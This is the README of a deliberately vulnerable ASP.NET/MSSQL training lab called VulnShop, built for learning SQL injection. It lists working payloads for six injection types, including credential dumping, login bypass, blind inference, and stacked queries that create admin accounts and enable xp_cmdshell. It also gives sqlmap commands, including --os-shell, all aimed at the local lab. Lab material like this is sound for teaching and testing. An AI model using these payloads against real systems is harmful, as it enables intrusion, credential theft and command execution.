# VulnShop — MSSQL SQL Injection Lab

> **⚠ LEGAL DISCLAIMER**
> This application is **intentionally vulnerable**. It is designed exclusively for
> **educational purposes** and **authorized penetration testing practice** in isolated,
> controlled lab environments.
>
> - **DO NOT** deploy on public-facing infrastructure.
> - **DO NOT** use against systems you do not own or have explicit written permission to test.
> - The authors accept no liability for misuse. Unauthorized use may violate the Computer Fraud
>   and Abuse Act (CFAA), the UK Computer Misuse Act, or equivalent legislation in your jurisdiction.

---

## What Is This?

**VulnShop** is a deliberately vulnerable ASP.NET Core 8 e-commerce application backed by
Microsoft SQL Server 2022. It demonstrates **six common SQL injection vulnerability types**,
each with a vulnerable and a secure implementation side-by-side.

Designed for:
- Security students learning SQLi from first principles
- Penetration testers practicing MSSQL-specific techniques
- Developers learning what NOT to do (and the secure fix)
- CTF players looking for a local lab environment

---

## Quick Start

### Prerequisites
- [Docker](https://docs.docker.com/get-docker/) and Docker Compose v2+
- ~2 GB free disk space (MSSQL image)

### Start the lab

```bash
git clone <this-repo>
cd MSSQL-InjectionLab
docker compose up --build
```

Wait ~60 seconds for SQL Server to start and the database to initialize.

| Service   | URL                         | Description                     |
|-----------|-----------------------------|---------------------------------|
| VulnShop  | http://localhost:8080       | Main vulnerable application     |
| Adminer   | http://localhost:8081       | Database GUI (pick MSSQL)       |
| MSSQL     | localhost:1433              | Direct SQL Server access        |

### Adminer login
- Server: `sqlserver`
- Username: `sa`
- Password: `VulnShop@2024!`
- Database: `VulnShopDB`

### Stop / reset

```bash
docker compose down          # Stop containers (data preserved)
docker compose down -v       # Stop and DELETE all data (full reset)
docker compose up --build    # Rebuild after code changes
```

---

## Default Credentials

| Username | Password     | Role  |
|----------|--------------|-------|
| admin    | admin123     | admin |
| jsmith   | password     | user  |
| alice    | alice2024    | user  |
| mallory  | m@ll0ry_evil | user  |

*All passwords are stored in plain text — intentionally, for demonstration purposes.*

---

## Vulnerability Inventory

### 1. Classic In-Band SQLi — `/search?q=`
**Type:** Classic / In-Band
**Difficulty:** Easy
**Parameter:** `q` (GET)

The search term is concatenated directly into a `LIKE` clause.

**Payloads:**
```
' OR '1'='1
' UNION SELECT 1,table_name,3,4,5,6,7 FROM information_schema.tables--
' UNION SELECT 1,Username+':'+Password,3,4,5,6,7 FROM Users--
' UNION SELECT 1,FlagValue,3,4,5,6,7 FROM secret_flags--
```

**sqlmap:**
```bash
sqlmap -u "http://localhost:8080/search?q=test&mode=vuln" \
  --dbms=mssql -p q --dbs
sqlmap -u "http://localhost:8080/search?q=test&mode=vuln" \
  --dbms=mssql -p q -D VulnShopDB -T Users --dump
```

---

### 2. Authentication Bypass — `/login`
**Type:** Auth Bypass
**Difficulty:** Easy
**Parameter:** `Username`, `Password` (POST)

Username is injected into a `WHERE Username='...' AND Password='...'` clause.

**Payloads:**
```
Username: admin'--            (any password)
Username: ' OR '1'='1'--      (any password, logs in as first user)
Username: ' OR 1=1--          (any password)
```

**sqlmap:**
```bash
sqlmap -u "http://localhost:8080/login" \
  --data="Username=admin&Password=x&Mode=vuln" \
  --dbms=mssql --forms --level=3 --risk=2
```

---

### 3. UNION-based SQLi — `/product?id=`
**Type:** UNION-based In-Band
**Difficulty:** Medium
**Parameter:** `id` (GET)

Integer parameter is inserted as a raw SQL fragment, enabling UNION injection.

**Column count:** 7
**Reflected columns:** 2 (Name), 3 (Description)

**Payloads:**
```
0 UNION SELECT 1,2,3,4,5,6,7--                              (column discovery)
0 UNION SELECT 1,@@version,@@servername,4,5,6,7--           (fingerprint)
0 UNION SELECT 1,Username,Password,Role,5,6,7 FROM Users--  (credentials)
0 UNION SELECT 1,FlagName,FlagValue,4,5,6,7 FROM secret_flags--  (CTF flags)
```

**sqlmap:**
```bash
sqlmap -u "http://localhost:8080/product?id=1&mode=vuln" \
  --dbms=mssql -p id --technique=U \
  -D VulnShopDB -T secret_flags --dump
```

---

### 4. Boolean-based Blind SQLi — `/orders?user=`
**Type:** Blind Boolean
**Difficulty:** Medium
**Parameter:** `user` (GET)

No extra data returned — infer truths by observing whether orders appear or not.

**Payloads:**
```
admin' AND 1=1--                                            (TRUE → orders shown)
admin' AND 1=2--                                            (FALSE → no orders)
admin' AND (SELECT COUNT(*) FROM secret_flags)>0--          (check table exists)
admin' AND SUBSTRING((SELECT FlagValue FROM secret_flags WHERE Id=1),1,4)='FLAG'--
```

**sqlmap:**
```bash
sqlmap -u "http://localhost:8080/orders?user=admin&mode=vuln" \
  --dbms=mssql -p user --technique=B --level=3 \
  -D VulnShopDB -T Users --dump
```

---

### 5. Time-based Blind SQLi — `/profile?username=`
**Type:** Blind Time-based (WAITFOR DELAY)
**Difficulty:** Hard
**Parameter:** `username` (GET)

Inject MSSQL `WAITFOR DELAY` to cause measurable delays based on conditional expressions.

**Payloads:**
```
admin'; WAITFOR DELAY '0:0:5'--                             (5-second delay)
'; IF (SELECT COUNT(*) FROM secret_flags)>0 WAITFOR DELAY '0:0:3'--
'; IF (SELECT SUBSTRING(password,1,1) FROM Users WHERE username='admin')='a' WAITFOR DELAY '0:0:3'--
```

Watch the **Response time** displayed on the page — delays > 3000ms indicate TRUE.

**sqlmap:**
```bash
sqlmap -u "http://localhost:8080/profile?username=admin&mode=vuln" \
  --dbms=mssql -p username --technique=T --time-sec=5 --level=5 \
  -D VulnShopDB -T Users --dump
```

---

### 6. Stacked Queries — `/admin/users?role=`
**Type:** Stacked Queries / Out-of-Band
**Difficulty:** Hard
**Parameter:** `role` (GET)

MSSQL allows multiple statements per query. Semicolons inject arbitrary SQL statements.

**Payloads:**
```sql
-- Add an admin account:
user'; INSERT INTO Users(Username,Password,Email,Role) VALUES('pwned','pass','p@p.com','admin')--

-- Escalate privileges:
user'; UPDATE Users SET Role='admin' WHERE Username='jsmith'--

-- Enable OS commands (requires SA):
user'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;
       EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
       EXEC xp_cmdshell 'whoami'--
```

**sqlmap:**
```bash
sqlmap -u "http://localhost:8080/admin/users?role=user&mode=vuln" \
  --dbms=mssql -p role --technique=S --level=3 --os-shell
```

---

## CTF Flags

The `secret_flags` table contains 8 CTF-style flags:

| Flag | Hint |
|------|------|
| FLAG{union_select_master}      | UNION injection on /product |
| FLAG{blind_boolean_sleuth}     | Boolean blind on /orders |
| FLAG{time_based_ninja}         | WAITFOR DELAY on /profile |
| FLAG{stacked_query_destroyer}  | Stacked queries on /admin/users |
| FLAG{auth_bypass_champion}     | Login bypass on /login |
| FLAG{sa_credentials_exposed}   | SA password in docker-compose.yml |
| FLAG{information_schema_leak}  | Enumerate via information_schema |
| FLAG{xp_cmdshell_king}         | Enable xp_cmdshell via stacked queries |

---

## Useful URLs

| Page           | URL                                    |
|----------------|----------------------------------------|
| Home           | http://localhost:8080/                 |
| Search (vuln)  | http://localhost:8080/search?mode=vuln |
| Login (vuln)   | http://localhost:8080/login?mode=vuln  |
| Product (vuln) | http://localhost:8080/product?id=1&mode=vuln |
| Orders (vuln)  | http://localhost:8080/orders?user=admin&mode=vuln |
| Profile (vuln) | http://localhost:8080/profile?username=admin&mode=vuln |
| Admin (vuln)   | http://localhost:8080/admin/users?role=user&mode=vuln |
| Request Logs   | http://localhost:8080/logs             |
| Cheatsheet     | http://localhost:8080/cheatsheet       |
| Learn          | http://localhost:8080/learn            |
| Adminer DB GUI | http://localhost:8081                  |

---

## sqlmap Quick Reference

```bash
# Basic detection
sqlmap -u "http://localhost:8080/search?q=test&mode=vuln" --dbms=mssql --dbs

# Dump all tables in VulnShopDB
sqlmap -u "http://localhost:8080/search?q=test&mode=vuln" \
  --dbms=mssql -D VulnShopDB --tables

# Dump specific table
sqlmap -u "http://localhost:8080/search?q=test&mode=vuln" \
  --dbms=mssql -D VulnShopDB -T Users --dump

# POST form
sqlmap -u "http://localhost:8080/login" \
  --data="Username=admin&Password=x&Mode=vuln" \
  --dbms=mssql --level=3 --risk=2

# Time-based blind
sqlmap -u "http://localhost:8080/profile?username=admin&mode=vuln" \
  --dbms=mssql --technique=T --time-sec=5

# OS shell (stacked queries endpoint, requires SA privileges)
sqlmap -u "http://localhost:8080/admin/users?role=user&mode=vuln" \
  --dbms=mssql --os-shell
```

---

## Architecture

```
MSSQL-InjectionLab/
├── docker-compose.yml          # Orchestration (webapp + sqlserver + adminer)
├── Dockerfile                  # Multi-stage ASP.NET Core 8 build
├── init.sql                    # DB schema + seed data + CTF flags
├── README.md                   # This file
└── VulnShop/                   # ASP.NET Core 8 Razor Pages app
    ├── VulnShop.csproj
    ├── Program.cs
    ├── appsettings.json
    ├── Data/
    │   ├── RequestLogStore.cs  # In-memory request/SQL log
    │   └── SqlHelper.cs        # ADO.NET reader helpers
    ├── Middleware/
    │   └── RequestLoggingMiddleware.cs
    ├── Models/                 # User, Product, Order, Category, LogEntry
    ├── Pages/
    │   ├── Index.cshtml        # Home / inventory page
    │   ├── Search.cshtml       # Classic SQLi
    │   ├── Login.cshtml        # Auth bypass SQLi
    │   ├── Product.cshtml      # UNION-based SQLi
    │   ├── Orders.cshtml       # Boolean blind SQLi
    │   ├── Profile.cshtml      # Time-based blind SQLi
    │   ├── Admin/Users.cshtml  # Stacked queries SQLi
    │   ├── Logs.cshtml         # Request/SQL audit log viewer
    │   ├── Cheatsheet.cshtml   # All working payloads
    │   └── Learn.cshtml        # SQLi theory guide
    └── wwwroot/
        ├── css/site.css
        └── js/site.js
```

---

## Environment Variables

| Variable                         | Default          | Description                           |
|----------------------------------|------------------|---------------------------------------|
| `VULN_MODE`                      | `true`           | Global vuln/secure toggle indicator   |
| `ASPNETCORE_ENVIRONMENT`         | `Development`    | Enables verbose logging               |
| `ConnectionStrings__DefaultConnection` | (see compose) | MSSQL connection string          |

---

## Secure vs Vulnerable — Summary

| Endpoint  | Vulnerability        | Secure Fix Used                        |
|-----------|----------------------|----------------------------------------|
| /search   | String concatenation | Parameterized query (`@Term`)          |
| /login    | Auth bypass          | Stored procedure with parameters       |
| /product  | Untyped int param    | `int.Parse()` + parameterized query    |
| /orders   | Subquery injection   | Stored procedure with parameters       |
| /profile  | WAITFOR DELAY        | Whitelist regex + parameterized query  |
| /admin/users | Stacked queries  | Whitelist + parameterized + least priv |

---

*VulnShop SQLi Lab — For authorized educational and penetration testing use only.*
